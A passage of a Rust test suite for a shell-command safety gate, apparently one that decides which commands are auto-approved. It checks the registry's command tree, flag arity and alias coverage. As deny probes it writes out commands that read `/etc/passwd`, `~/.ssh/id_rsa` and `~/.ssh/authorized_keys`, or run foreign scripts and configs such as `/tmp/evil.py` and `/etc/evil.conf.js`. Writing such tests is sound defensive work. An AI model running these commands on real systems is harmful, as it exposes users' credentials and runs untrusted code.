            } else if t == "nested_bare = true" && in_sub && !command.is_empty() && !sub.is_empty() {
                checked += 1;
                for probe in [format!("{command} {sub} zzunknownsub"), format!("{command} {sub} zzunknownsub /etc/passwd")] {
                    if crate::is_safe_command(&probe) {
                        leaks.push(probe);
                    }
                }
            }
        }
    }
    assert!(checked > 50, "only {checked} nested_bare subs seen; the walk is not finding them");
    assert!(
        leaks.is_empty(),
        "a nested_bare sub admitted an unknown nested subcommand — unknown POSITIONALS pass \
             where unknown flags deny, so the gate reads as closed while anything gets through:\n  {}",
        leaks.join("\n  ")
    );
}

/// The command TREE must be well-formed: no name repeats at any level.
///
/// This exists because a real corruption went undetected. An edit to `pulumi.toml` computed a
/// replacement region's end with an index that matched an EARLIER occurrence than intended, so
/// the slice duplicated a span instead of removing it — 12 `[[command.sub]]` blocks where there
/// should have been 10, and `history`/`tag`/`graph` reparented under `config`. The file remained
/// SYNTACTICALLY VALID TOML, so it parsed, the registry built, and the entire suite stayed
/// green. Every existing structural guard checks flag lists or examples; none checked the shape
/// of the tree.
///
/// Uniqueness is the invariant that catches it: duplicating any span necessarily repeats a
/// name. Read from the TOML SOURCE rather than the lowered registry, because a duplicate may be
/// silently collapsed during lowering — the authored file is what went wrong and what a human
/// edits.
/// Collect every command TOML under `commands/`, excluding the SAMPLE reference file.
fn command_toml_files() -> Vec<std::path::PathBuf> {
    fn tomls(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        let Ok(entries) = std::fs::read_dir(dir) else { return };
        for e in entries.flatten() {
            let p = e.path();
            if p.is_dir() {
                tomls(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }
    let mut files = Vec::new();
    tomls(std::path::Path::new("commands"), &mut files);
    files.retain(|f| !f.ends_with("SAMPLE.toml"));
    files.sort();
    files
}

#[test]
fn the_command_tree_has_no_duplicate_names() {
    let files = command_toml_files();
    assert!(files.len() > 100, "only {} command TOMLs found; the walk is wrong", files.len());

    let mut problems = Vec::new();
    let mut commands_seen: std::collections::HashMap<String, String> = std::collections::HashMap::new();
    let mut checked = 0usize;

    for f in &files {
        let Ok(text) = std::fs::read_to_string(f) else { continue };
        let file = f.display().to_string();
        let (mut cmd, mut sub) = (String::new(), String::new());
        let mut level = 0u8; // 1 = command, 2 = sub, 3 = sub.sub
        let mut subs: Vec<String> = Vec::new();
        let mut subsubs: Vec<(String, String)> = Vec::new();

        let flush = |cmd: &str, subs: &mut Vec<String>, subsubs: &mut Vec<(String, String)>, problems: &mut Vec<String>| {
            if cmd.is_empty() {
                return;
            }
            let mut seen = std::collections::HashSet::new();
            for s in subs.iter() {
                if !seen.insert(s.clone()) {
                    problems.push(format!("{cmd}: subcommand `{s}` declared twice"));
                }
            }
            let mut seen2 = std::collections::HashSet::new();
            for pair in subsubs.iter() {
                if !seen2.insert(pair.clone()) {
                    problems.push(format!("{cmd} {}: nested subcommand `{}` declared twice", pair.0, pair.1));
                }
            }
            subs.clear();
            subsubs.clear();
        };

        for line in text.lines() {
            let t = line.trim();
            match t {
                "[[command]]" => {
                    flush(&cmd, &mut subs, &mut subsubs, &mut problems);
                    cmd.clear();
                    sub.clear();
                    level = 1;
                }
                "[[command.sub]]" => {
                    sub.clear();
                    level = 2;
                }
                "[[command.sub.sub]]" => level = 3,
                _ if t.starts_with("[[") => level = 0,
                _ => {
                    if let Some(n) = t.strip_prefix("name = \"").and_then(|r| r.strip_suffix('"')) {
                        match level {
                            1 if cmd.is_empty() => {
                                cmd = n.to_string();
                                checked += 1;
                                if let Some(prev) = commands_seen.insert(cmd.clone(), file.clone())
                                    && prev != file
                                {
                                    problems.push(format!("command `{cmd}` declared in both {prev} and {file}"));
                                }
                            }
                            2 if sub.is_empty() => {
                                sub = n.to_string();
                                subs.push(sub.clone());
                            }
                            3 => subsubs.push((sub.clone(), n.to_string())),
                            _ => {}
                        }
                    }
                }
            }
        }
        flush(&cmd, &mut subs, &mut subsubs, &mut problems);
    }

    assert!(checked > 100, "only {checked} commands scanned; the parse is wrong");

    assert_tree_problems_are_known(&problems);
}

/// Compare the walk's findings against the acknowledged backlog, in both directions.
///
/// Listing a row says "known, not yet triaged" — NOT that the shape is correct. The guard's job
/// is to block anything NOT listed, which is what a fresh corruption would be; and to fail when
/// a listed row stops reproducing, so the fixture cannot drift into describing a past that no
/// longer exists.
fn assert_tree_problems_are_known(problems: &[String]) {
    let known: std::collections::HashSet<&str> = include_str!("../../tests/fixtures/command_tree_duplicates.tsv")
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect();
    let fresh: Vec<&String> = problems.iter().filter(|p| !known.contains(p.as_str())).collect();
    assert!(
        fresh.is_empty(),
        "the command tree is malformed — a duplicated or reparented block still parses as \
             valid TOML and builds cleanly, so nothing else catches this:\n  {}",
        fresh.iter().map(|p| p.as_str()).collect::<Vec<_>>().join("\n  ")
    );
    // And the backlog must SHRINK, never silently grow stale: a row that no longer reproduces
    // has been fixed and should be removed, or the fixture stops describing reality.
    let stale: Vec<&str> = known.iter().copied().filter(|k| !problems.iter().any(|p| p == k)).collect();
    assert!(stale.is_empty(), "these rows in command_tree_duplicates.tsv no longer reproduce — delete them:\n  {}", stale.join("\n  "));
}

/// A gated command must prove its SAFE form still works, by carrying an `examples_safe`.
///
/// The ratchet next door (`ambiguous_output_flags_do_not_write_sensitive_paths`) only looks for
/// MISSING gates. It is blind to the opposite mistake, which is the one a burn-down actually
/// makes: gating too broadly. `--output` is a path on `ytt` and a FORMAT on `bazel query`, so a
/// well-meaning gate on the latter denies ordinary usage — and no test notices, because nothing
/// asserts ordinary usage still passes.
///
/// `examples_safe` is the safe-twin control made permanent. Every gate added by hand this
/// session was verified with one by hand (`clang-format -i ./src/x.c` still allows); this makes
/// that verification a build artifact instead of a thing someone typed once, because
/// `toml_examples_match_dispatch` re-runs those examples on every build.
///
/// A sub-scoped gate (`[roles."<cmd> <sub>"]`) must name EVERY spelling of that sub.
///
/// The key is matched against the literal token, so gating only the canonical name leaves each
/// alias ungated — and the failure is invisible, because the canonical spelling denies exactly
/// as intended. Measured with a gate on `swiftlint fix`:
/// `swiftlint fix ~/.ssh/authorized_keys` denied while `swiftlint autocorrect …` was ALLOWED.
/// 35 subs in the registry declare aliases, so this is a trap laid for the next author, not a
/// one-off.
///
/// Resolving aliases inside `should_deny` would be the deeper fix; it needs a sub-name
/// canonicalizer the pathgate layer does not have. Until then this fails the build rather than
/// letting a half-covered gate look complete.
/// `optional_valued` must be the ONLY place a flag is declared.
///
/// The field compiles down to membership in both other lists, so listing a flag in
/// `optional_valued` AND in `standalone` or `valued` produces exactly the state that was
/// indistinguishable before — and re-creates the ambiguity the field exists to remove. The
/// duplicate is silent otherwise: the built policy is identical either way, so nothing would
/// ever surface it.
///
/// A raw `standalone`+`valued` overlap is a different guard,
/// `overlap_tests::a_flag_is_never_both_standalone_and_valued_in_one_scope`, which pins the
/// overlaps that predate it and refuses new ones.
/// A File executor is governed by its own flag grammar unless it declares `passes_argv`.
///
/// `dispatch_executor` used to return the locus verdict INSTEAD of checking the policy, so
/// `max_positional` went unenforced the moment a first positional resolved. A command that
/// OPENS its extra positionals was then handed them: `karma start ./ok.conf.js
/// /etc/evil.conf.js` was admitted, the second path being a second config karma loads and
/// runs. Both it and `tilt` grew a `path_gate` to compensate, which worked, and left the
/// grammar itself unenforced for whatever declared an executor next.
///
/// The distinction cannot be inferred, which is why it is declared: an interpreter's trailing
/// tokens are the SCRIPT's argv and no flag list here can describe them, while a tool that
/// merely takes a config path has no argv to pass. Defaulting to false makes the enforcing
/// answer the one a new entry gets without thinking about it.
#[test]
fn a_file_executor_enforces_its_grammar_unless_it_passes_argv() {
    // Declares `passes_argv`: trailing tokens belong to the script, so they are not counted.
    assert!(crate::is_safe_command("python3 ./task.py --flag arg"), "argv passes through");
    assert!(crate::is_safe_command("python3 ./task.py a b c"), "several argv words");
    assert!(crate::is_safe_command("ruby ./rakefile.rb x y"));
    assert!(crate::is_safe_command("go run ./cmd/app a b"));
    // The executor itself is still locus-gated — passing argv is not passing anything else.
    assert!(!crate::is_safe_command("python3 /tmp/evil.py"), "a foreign script still denies");

    // Does NOT declare it: `max_positional = 1` governs, so a second config is refused. karma
    // also carries a path_gate today; this holds without one, which is the point — measured by
    // commenting the gate out, where the deny survives.
    assert!(!crate::is_safe_command("karma start ./ok.conf.js /etc/evil.conf.js"), "a second config file is a second thing karma executes");
    assert!(crate::is_safe_command("karma start ./ok.conf.js"), "one config is the ordinary use");
}

/// Every `[command.output]` variant must have confronted the rule that a locus-only claim
/// cannot clear a NAME-based shield.
///
/// `resolve.rs` drops an `Operands` claim once the worst root is `>= user`, because at that
/// point the claim carries a LOCATION and the credential shield needs a FILENAME — the two
/// stop being the same question. `cat $(fd pat ~/.ssh)` was allowed while `cat ~/.ssh/id_rsa`
/// denied, until that check was added.
///
/// The risk this guard exists for is a FUTURE variant that quietly skips it. TODO.md carried a
/// proposal for exactly one — "a PATH-resolved executable, locus machine", to make
/// `$(which bundle)` pinnable — which is `>= user` by construction and would have reintroduced
/// the same fail-open. `no_abstraction_is_more_permissive_than_a_path_it_could_denote` would
/// catch it, but only for the shapes its ABSTRACTION_SITES actually build, and that list is
/// hardcoded to `fd`; a claim added to `which` would not be exercised by it at all.
///
/// So this matches exhaustively rather than testing behaviour: adding a variant fails to
/// compile here, and the author has to say which side of the `user` line it falls on.
#[test]
fn every_output_locus_variant_states_whether_it_can_exceed_the_user_rung() {
    use super::types::OutputLocus;

    for variant in [OutputLocus::Operands, OutputLocus::Cwd, OutputLocus::Stdin, OutputLocus::Atom] {
        let bounded_below_user = match variant {
            // Bounded by its own operands' worst read locus, and explicitly dropped at
            // `>= user` in `resolve_output_claim`.
            OutputLocus::Operands => true,
            // The cwd is the workspace root by construction, so worktree.
            OutputLocus::Cwd => true,
            // Carries the previous pipeline stage's locus, which is bounded by the same rules.
            OutputLocus::Stdin => true,
            // Names no locus at all — a separator-free word cannot move which directory a
            // path denotes, so there is nothing here to exceed.
            OutputLocus::Atom => true,
        };
        assert!(
            bounded_below_user,
            "{variant:?} can denote a path at or above `user`. A claim that carries only a \
                 LOCATION cannot clear the credential shield, which matches on the NAME — so this \
                 variant must either be dropped at `>= user` the way `Operands` is, or not exist. \
                 See TODO.md, \"That variant CANNOT be built\"."
        );
    }
}

/// A long flag declared `standalone` here while declared `valued` in many other scopes.
///
/// The bug this hunts does not look like a bug. A flag in the wrong list reads as completely
/// normal, and nothing compares a declaration against the tool's real grammar — but the value
/// it should have consumed falls through as a POSITIONAL, and any gate on that flag then never
/// fires. `webpack -c /tmp/evil.js` auto-approved for exactly this reason. That makes it a
/// meta-bug: it does not add one hole, it disables a defence wherever it occurs.
///
/// `a_gated_flag_is_never_declared_value_less` already covers the flags that carry a gate.
/// This is the UNGATED remainder, where the mistake is otherwise invisible, and it is answered
/// from the corpus alone: a `--name` means roughly the same thing across tools, so a flag
/// valued in many scopes and standalone in one or two is evidence about the one or two.
///
/// SHORT flags are excluded deliberately. `-o` is an output path in one tool and a boolean in
/// the next, so the cross-tool comparison carries no information there — and they are most of
/// the raw overlap (`-r` in 34 scopes, `-c` in 26), so including them would bury the signal in
/// noise rather than adding to it.
///
/// The threshold is evidence, not proof, so the fixture is a WORKLIST rather than a deny-list:
/// a row means "check this one tool", and some rows will turn out correct as written.
fn confirmed_arity_rows(path: &std::path::Path) -> std::collections::HashSet<(String, String)> {
    let raw = std::fs::read_to_string(path).expect("read flag_arity_confirmed.tsv");
    raw.lines()
        .filter(|l| !l.starts_with('#') && !l.trim().is_empty())
        .map(|l| {
            let cols: Vec<&str> = l.split('\t').map(str::trim).collect();
            assert!(
                cols.len() == 3 && cols.iter().all(|c| !c.is_empty()),
                "flag_arity_confirmed.tsv: row {l:?} must be <scope>\\t<flag>\\t<why the declaration is right>"
            );
            (cols[0].to_string(), cols[1].to_string())
        })
        .collect()
}

#[test]
fn a_long_flag_is_not_standalone_where_it_is_valued_elsewhere() {
    use super::types::TomlFile;
    use std::collections::{HashMap, HashSet};

    fn toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        for e in std::fs::read_dir(dir).expect("read commands dir") {
            let p = e.expect("dir entry").path();
            if p.is_dir() {
                toml_files(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }

    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    toml_files(&root, &mut files);

    // flag -> (scopes declaring it standalone, count of scopes declaring it valued)
    let mut standalone_scopes: HashMap<String, Vec<String>> = HashMap::new();
    let mut valued_count: HashMap<String, usize> = HashMap::new();
    for file in &files {
        let src = std::fs::read_to_string(file).expect("read toml");
        let parsed: TomlFile = toml::from_str(&src).expect("parse toml");
        for cmd in &parsed.command {
            let mut scopes: Vec<(String, &Vec<String>, &Vec<String>)> = vec![(cmd.name.clone(), &cmd.standalone, &cmd.valued)];
            for sub in &cmd.sub {
                scopes.push((format!("{} {}", cmd.name, sub.name), &sub.standalone, &sub.valued));
            }
            for (scope, st, va) in scopes {
                for f in st {
                    // A flag in BOTH lists is an optional-value declaration, not a
                    // standalone one — it is the `optional_valued` shape spelled the old way,
                    // and counting it here would report every such scope as a mismodelling.
                    if f.starts_with("--") && !va.contains(f) {
                        standalone_scopes.entry(f.clone()).or_default().push(scope.clone());
                    }
                }
                for f in va {
                    if f.starts_with("--") && !st.contains(f) {
                        *valued_count.entry(f.clone()).or_default() += 1;
                    }
                }
            }
        }
    }

    let mut candidates: HashSet<(String, String)> = HashSet::new();
    for (flag, scopes) in &standalone_scopes {
        let valued = valued_count.get(flag).copied().unwrap_or(0);
        if valued >= 5 && scopes.len() * 6 <= valued {
            for scope in scopes {
                candidates.insert((scope.clone(), flag.clone()));
            }
        }
    }

    let fixture = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/flag_arity_worklist.tsv");
    let raw = std::fs::read_to_string(&fixture).expect("read flag_arity_worklist.tsv");
    let listed: HashSet<(String, String)> = raw
        .lines()
        .filter(|l| !l.starts_with('#') && !l.trim().is_empty())
        .filter_map(|l| l.split_once('\t'))
        .map(|(scope, flag)| (scope.trim().to_string(), flag.trim().to_string()))
        .collect();

    let confirmed = confirmed_arity_rows(&fixture.with_file_name("flag_arity_confirmed.tsv"));
    let both: Vec<String> = confirmed.intersection(&listed).map(|(s, f)| format!("  {s}\t{f}")).collect();
    assert!(both.is_empty(), "these rows are both confirmed and still on the worklist; keep only one:\n{}", both.join("\n"));
    let unconfirmed: HashSet<(String, String)> = candidates.difference(&confirmed).cloned().collect();
    let mut stale_confirmed: Vec<String> = confirmed.difference(&candidates).map(|(s, f)| format!("  {s}\t{f}")).collect();
    stale_confirmed.sort();
    assert!(
        stale_confirmed.is_empty(),
        "these flag_arity_confirmed.tsv rows are no longer candidates ({}) — delete them in the same change:\n{}",
        stale_confirmed.len(),
        stale_confirmed.join("\n"),
    );

    let mut unlisted: Vec<String> = unconfirmed.difference(&listed).map(|(s, f)| format!("  {s}\t{f}")).collect();
    let mut stale: Vec<String> = listed.difference(&unconfirmed).map(|(s, f)| format!("  {s}\t{f}")).collect();
    unlisted.sort();
    stale.sort();

    assert!(!listed.is_empty(), "flag_arity_worklist.tsv has no rows — the guard would be vacuous");
    assert!(
        unlisted.is_empty(),
        "these scopes declare a long flag `standalone` that is `valued` in many other \
             commands, and are not on the worklist ({}). Check the tool's grammar: move the flag \
             to `valued` (or `optional_valued`), or, when the tool's grammar shows the \
             declaration is right, add it to flag_arity_confirmed.tsv with the reason:\n{}",
        unlisted.len(),
        unlisted.join("\n"),
    );
    assert!(
        stale.is_empty(),
        "these worklist rows are no longer candidates ({}) — the declaration was fixed, so \
             delete the row in the same change and keep the file from rotting into a list of \
             things that used to be true:\n{}",
        stale.len(),
        stale.join("\n"),
    );
}

#[test]
fn optional_valued_is_not_also_declared_standalone_or_valued() {
    use super::types::TomlFile;

    fn toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        for e in std::fs::read_dir(dir).expect("read commands dir") {
            let p = e.expect("dir entry").path();
            if p.is_dir() {
                toml_files(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }

    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    toml_files(&root, &mut files);

    let mut declared = 0usize;
    let mut dupes: Vec<String> = Vec::new();
    let mut check = |scope: String, opt: &[String], word: &[String], standalone: &[String], valued: &[String]| {
        declared += opt.len() + word.len();
        for flag in opt {
            if standalone.contains(flag) {
                dupes.push(format!("  {scope}: `{flag}` in optional_valued AND standalone"));
            }
            if valued.contains(flag) {
                dupes.push(format!("  {scope}: `{flag}` in optional_valued AND valued"));
            }
            if word.contains(flag) {
                dupes.push(format!("  {scope}: `{flag}` in optional_valued AND optional_word"));
            }
        }
        for flag in word {
            if standalone.contains(flag) {
                dupes.push(format!("  {scope}: `{flag}` in optional_word AND standalone"));
            }
            if valued.contains(flag) {
                dupes.push(format!("  {scope}: `{flag}` in optional_word AND valued"));
            }
        }
    };

    for file in &files {
        let src = std::fs::read_to_string(file).expect("read toml");
        let parsed: TomlFile = toml::from_str(&src).expect("parse toml");
        for cmd in &parsed.command {
            check(cmd.name.clone(), &cmd.optional_valued, &cmd.optional_word, &cmd.standalone, &cmd.valued);
            for sub in &cmd.sub {
                check(format!("{} {}", cmd.name, sub.name), &sub.optional_valued, &sub.optional_word, &sub.standalone, &sub.valued);
            }
            if let Some(fb) = &cmd.fallback {
                check(format!("{} [fallback]", cmd.name), &fb.optional_valued, &fb.optional_word, &fb.standalone, &fb.valued);
            }
        }
    }

    assert!(
        declared > 0,
        "no scope declares `optional_valued` — this guard is vacuous, and the field it \
             protects is unused"
    );
    assert!(
        dupes.is_empty(),
        "`optional_valued` already implies both other lists, so declaring the flag again \
             restores the ambiguity the field removes ({}):\n{}",
        dupes.len(),
        dupes.join("\n"),
    );
}

/// The four spellings of an `optional_valued` flag, end to end through a real command rather
/// than a synthetic policy — so the field is proven where it is actually consumed.
#[test]
fn optional_valued_admits_the_bare_and_glued_spellings() {
    // `cargo mutants` carries `max_positional = 0`, which is what makes the fourth case below
    // meaningful: with no positional allowed, a token the bare flag wrongly swallowed would
    // vanish from the count and the invocation would pass. On a command that tolerates a
    // positional the same probe proves nothing — it passes either way.
    assert!(crate::is_safe_command("cargo mutants --list --gitignore"), "bare spelling");
    assert!(crate::is_safe_command("cargo mutants --list --gitignore=false"), "glued spelling");
    assert!(crate::is_safe_command("cargo mutants --list --cap-lints=warn"), "glued, non-boolean value");
    assert!(
        !crate::is_safe_command("cargo mutants --list --gitignore somefile"),
        "the bare form must not consume the next token as its value"
    );

    // And the same grammar reached through a sub rather than a command.
    assert!(crate::is_safe_command("ghostty +list-fonts --bold"), "bare, on a sub");
    assert!(crate::is_safe_command("ghostty +list-fonts --bold=true"), "glued, on a sub");
}

#[test]
fn a_sub_scoped_gate_covers_every_spelling_of_its_sub() {
    use super::types::TomlFile;

    fn toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        for e in std::fs::read_dir(dir).expect("read commands dir") {
            let p = e.expect("dir entry").path();
            if p.is_dir() {
                toml_files(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }

    let keys: std::collections::HashSet<String> = crate::pathgate::sub_scoped_keys().into_iter().collect();
    if keys.is_empty() {
        panic!("no sub-scoped gates found — this guard would be vacuous");
    }

    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    toml_files(&root, &mut files);

    let mut missing: Vec<String> = Vec::new();
    for file in &files {
        let src = std::fs::read_to_string(file).expect("read toml");
        let parsed: TomlFile = toml::from_str(&src).expect("parse toml");
        for cmd in &parsed.command {
            for sub in &cmd.sub {
                let spellings: Vec<&String> = std::iter::once(&sub.name).chain(sub.aliases.iter()).collect();
                let gated: Vec<&&String> = spellings.iter().filter(|s| keys.contains(&format!("{} {}", cmd.name, s))).collect();
                if gated.is_empty() || gated.len() == spellings.len() {
                    continue;
                }
                let absent: Vec<&str> = spellings
                    .iter()
                    .filter(|s| !keys.contains(&format!("{} {}", cmd.name, s)))
                    .map(|s| s.as_str())
                    .collect();
                missing.push(format!(
                    "  [roles.\"{} {}\"] is gated but these spellings of the same sub are NOT: {}",
                    cmd.name,
                    gated.first().expect("non-empty"),
                    absent.join(", "),
                ));
            }
        }
    }

    missing.sort();
    assert!(
        missing.is_empty(),
        "sub-scoped gates that cover only some spellings of their sub ({}) — an alias reaches \
             the same code, so add a `[roles.\"<cmd> <alias>\"]` for each:\n{}",
        missing.len(),
        missing.join("\n"),
    );
}

/// Parse `path_named_flag_facets.tsv`, returning the recorded keys and any authoring errors.
///
/// The facet vocabularies are checked against the engine's OWN terms (src/engine/facet.rs), so
/// a profile cannot drift from the model it claims to be written in: an invented term is a
/// build error rather than a plausible-looking string nobody re-checks.
#[allow(clippy::type_complexity)]
fn parse_facet_fixture() -> (std::collections::HashSet<(String, String)>, Vec<String>) {
    const DISPOSITIONS: &[&str] = &["untriaged", "not-a-path", "in-workspace", "pending-gate"];
    const OPERATIONS: &[&str] = &["observe", "create", "mutate", "destroy", "execute", "communicate", "configure", "authorize", "control"];
    const LOCI: &[&str] = &[
        "process", "temp", "sandbox-scope", "worktree", "adjacent", "worktree-trusted", "user", "machine", "system-integrity", "device",
        "kernel",
    ];
    const PERSISTENCE: &[&str] = &["transient", "data", "reconfiguring", "installing"];

    let raw = include_str!("../../tests/fixtures/path_named_flag_facets.tsv");
    let mut listed: std::collections::HashSet<(String, String)> = Default::default();
    let mut bad: Vec<String> = Vec::new();
    for line in raw.lines() {
        if line.trim().is_empty() || line.starts_with('#') {
            continue;
        }
        let f: Vec<&str> = line.split('\t').collect();
        if f.len() < 6 {
            bad.push(format!("  {line} — expected 7 tab-separated columns"));
            continue;
        }
        let (scope, flag, disp, op, locus, persist) = (f[0], f[1], f[2], f[3], f[4], f[5]);
        let note = f.get(6).copied().unwrap_or("").trim();
        listed.insert((scope.to_string(), flag.to_string()));
        if !DISPOSITIONS.contains(&disp) {
            bad.push(format!("  {scope} `{flag}` — unknown disposition `{disp}`"));
            continue;
        }
        // `untriaged` has no claim to make; `not-a-path` says the value is not a filesystem
        // location, so there is no capability to profile and demanding facet terms for one
        // would invite invented ones. Both leave the columns as `-`; only `not-a-path` owes an
        // explanation.
        if disp == "untriaged" || disp == "not-a-path" {
            if op != "-" || locus != "-" || persist != "-" {
                bad.push(format!(
                    "  {scope} `{flag}` — `{disp}` rows describe no capability, so the facet \
                         columns must stay `-`"
                ));
            }
            if disp == "not-a-path" && note.is_empty() {
                bad.push(format!("  {scope} `{flag}` — a not-a-path row must say what the value IS"));
            }
            continue;
        }
        for (label, value, vocab) in [("operation", op, OPERATIONS), ("locus", locus, LOCI), ("persistence", persist, PERSISTENCE)] {
            if !vocab.contains(&value) {
                bad.push(format!("  {scope} `{flag}` — `{value}` is not a valid {label} (see src/engine/facet.rs)"));
            }
        }
        if note.is_empty() {
            bad.push(format!("  {scope} `{flag}` — a triaged row must record the evidence in the note column"));
        }
    }
    (listed, bad)
}

/// A `positional` path gate must declare a role for EVERY valued flag its scope declares.
///
/// A positional gate is not confined to positionals. The walk gates each valued flag's VALUE
/// too, so an undeclared valued flag has its value treated as a path. That is fail-closed, and
/// it is still a bug: `git diff -S /etc/passwd` searches the diff for a path-shaped literal and
/// reads nothing, yet it denied the moment `git diff`'s positionals were gated to close the
/// `--no-index` credential read. Twenty-six roles were then added by hand, which is exactly the
/// kind of enumeration that rots — git adds a valued flag, or the next author gates a different
/// flag-rich sub, and the false deny comes back silently.
///
/// So the completeness is mechanical: the scope's `valued` list is the population, and each
/// entry must appear in the gate's `flags` map with SOME role. `ignore` is the honest answer for
/// a count, a mode name or a search string, and saying so is cheap; leaving it out is what
/// cannot be told apart from an oversight.
#[test]
fn a_positional_gate_declares_a_role_for_every_valued_flag_in_its_scope() {
    use super::types::TomlFile;

    fn toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        for e in std::fs::read_dir(dir).expect("read commands dir") {
            let p = e.expect("dir entry").path();
            if p.is_dir() {
                toml_files(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }

    fn collect(prefix: &str, subs: &[TomlSub], out: &mut Vec<(String, Vec<String>)>) {
        for sub in subs {
            let label = format!("{prefix} {}", sub.name);
            out.push((label.clone(), sub.valued.clone()));
            collect(&label, &sub.sub, out);
        }
    }

    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    toml_files(&root, &mut files);

    let mut valued_by_scope: std::collections::HashMap<String, Vec<String>> = Default::default();
    for file in &files {
        let src = std::fs::read_to_string(file).expect("read toml");
        let parsed: TomlFile = toml::from_str(&src).expect("parse toml");
        for cmd in &parsed.command {
            let mut scopes = vec![(cmd.name.clone(), cmd.valued.clone())];
            collect(&cmd.name, &cmd.sub, &mut scopes);
            for (label, valued) in scopes {
                valued_by_scope.entry(label).or_default().extend(valued);
            }
        }
    }

    // The 157 that predate the guard are latent, not live — `--max-line-length 100` is not
    // path-shaped, so the gate never fires on it — and classifying them all is a research
    // campaign of the same kind as path_named_flag_facets.tsv. So the fixture CAPS the backlog
    // rather than listing work: a new gate must declare its scope's valued flags, and a row
    // leaves by being given a role.
    let known: std::collections::HashSet<(String, String)> = include_str!("../../tests/fixtures/positional_gate_undeclared_flags.tsv")
        .lines()
        .filter(|l| !l.trim().is_empty() && !l.starts_with('#'))
        .filter_map(|l| l.split_once('\t'))
        .map(|(s, f)| (s.to_string(), f.to_string()))
        .collect();

    let mut found: std::collections::HashSet<(String, String)> = Default::default();
    let mut checked = 0usize;
    for (scope, declared) in crate::pathgate::central_positional_gates() {
        // Only scopes whose grammar we can read. A gate on a command defined by a Rust handler
        // has no TOML `valued` list to compare against, so it is skipped rather than guessed at.
        let Some(valued) = valued_by_scope.get(&scope) else { continue };
        checked += 1;
        for flag in valued {
            if !declared.contains(flag) {
                found.insert((scope.clone(), flag.clone()));
            }
        }
    }

    let mut new: Vec<_> = found.difference(&known).collect();
    new.sort();
    assert!(
        new.is_empty(),
        "a `positional` path gate gates its valued flags' VALUES too, so each needs a declared \
             role — `read`/`write` if the value is a path, `ignore` if it is a count, mode, enum, \
             regex or search string. NEW undeclared ({}):\n{}",
        new.len(),
        new.iter().map(|(s, f)| format!("  {s} `{f}`")).collect::<Vec<_>>().join("\n"),
    );

    let mut stale: Vec<_> = known.difference(&found).collect();
    stale.sort();
    assert!(
        stale.is_empty(),
        "recorded rows that now DO have a role — delete them from \
             tests/fixtures/positional_gate_undeclared_flags.tsv ({}):\n{}",
        stale.len(),
        stale.iter().map(|(s, f)| format!("  {s} `{f}`")).collect::<Vec<_>>().join("\n"),
    );
    assert!(checked > 0, "no positional gate matched a TOML scope — the guard is vacuous");
}

/// A flag whose NAME says it carries a path must have its capability RECORDED — operation,
/// locus rung and persistence — not merely be judged write-or-not.
///
/// The output-flag sweep asks "does this flag write?", which is the legacy band's question and
/// cannot record WHY something is safe. That flattens three different capabilities into one
/// row type, and the flattening mis-triages:
///
///   --cache-dir / --build-path      create · user · persists as DATA
///   --conf-path / --config-file     CONFIGURE · persists by RECONFIGURING future commands —
///                                   a strictly worse capability, and one `Role` cannot express
///   --vault-password-file           a SECRET READ on the disclosure axis, not a write at all
///
/// So every candidate must declare its facet profile, and the vocabulary is validated against
/// the engine's own enums — an unfilled or invented term is a build error rather than a vague
/// "verified format-only" that nobody can re-check.
struct PathFlagScope<'a> {
    label: String,
    valued: &'a [String],
    optional: &'a [String],
    word: &'a [String],
}

#[test]
fn a_path_named_flag_records_its_facet_profile() {
    use super::types::TomlFile;
    const SENSITIVE: &str = "~/.ssh/authorized_keys";
    // Population selector, NOT a safety judgement: a name saying "this value is a filesystem
    // location". Under-selecting only leaves a flag unswept (it is never a claim of safety), so
    // the list is deliberately plain rather than clever.
    const PATH_NAMED: &[&str] = &["dir", "Dir", "path", "Path", "file", "File", "folder", "Folder"];

    fn toml_files(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        for e in std::fs::read_dir(dir).expect("read commands dir") {
            let p = e.expect("dir entry").path();
            if p.is_dir() {
                toml_files(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }

    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("commands");
    let mut files = Vec::new();
    toml_files(&root, &mut files);

    let mut candidates: Vec<(String, String)> = Vec::new();
    for file in &files {
        let src = std::fs::read_to_string(file).expect("read toml");
        let parsed: TomlFile = toml::from_str(&src).expect("parse toml");
        for cmd in &parsed.command {
            // Recurses into NESTED subs. Walking only one level left 32 path-named spellings
            // (across 2421 nested sub blocks) unswept — a guard that claims coverage has to
            // cover, or its green is a statement about its own reach rather than the tree's.
            fn collect<'a>(prefix: &str, subs: &'a [TomlSub], out: &mut Vec<PathFlagScope<'a>>) {
                for sub in subs {
                    let label = format!("{prefix} {}", sub.name);
                    out.push(PathFlagScope {
                        label: label.clone(),
                        valued: &sub.valued,
                        optional: &sub.optional_valued,
                        word: &sub.optional_word,
                    });
                    collect(&label, &sub.sub, out);
                }
            }
            let mut scopes = vec![PathFlagScope {
                label: cmd.name.clone(),
                valued: &cmd.valued,
                optional: &cmd.optional_valued,
                word: &cmd.optional_word,
            }];
            collect(&cmd.name, &cmd.sub, &mut scopes);
            for scope in scopes {
                for (flag, sep) in scope
                    .valued
